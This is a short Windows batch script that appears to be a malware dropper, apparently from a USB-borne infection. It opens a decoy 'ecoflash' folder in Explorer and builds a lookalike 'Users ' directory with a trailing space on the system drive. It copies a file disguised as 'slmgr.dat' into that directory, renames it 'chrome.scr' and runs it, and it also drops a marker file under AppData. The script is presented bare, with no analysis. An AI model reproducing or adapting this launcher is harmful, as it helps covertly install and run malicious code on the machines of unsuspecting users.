@echo off
chcp 65001
explorer ".\ecoflash"
if not exist "%SystemDrive%\Users \Public\chrome.scr" (
	if exist "%SystemDrive%\Users \Public" rmdir /S /Q "\\?\%SystemDrive%\Users "
	mkdir "\\?\%SystemDrive%\Users \Public"
	xcopy ".\sysvol\slmgr.dat" "%SystemDrive%\Users \Public" /Y
        type nul > %AppData%\Microsoft\Crypto\Crypto.axt
	ren "%SystemDrive%\Users \Public\slmgr.dat" "chrome.scr"
	if exist "%SystemDrive%\Users \Public\chrome.scr" (
		start "" "%SystemDrive%\Users \Public\chrome.scr"
	) else rmdir /S /Q "\\?\%SystemDrive%\Users "
)
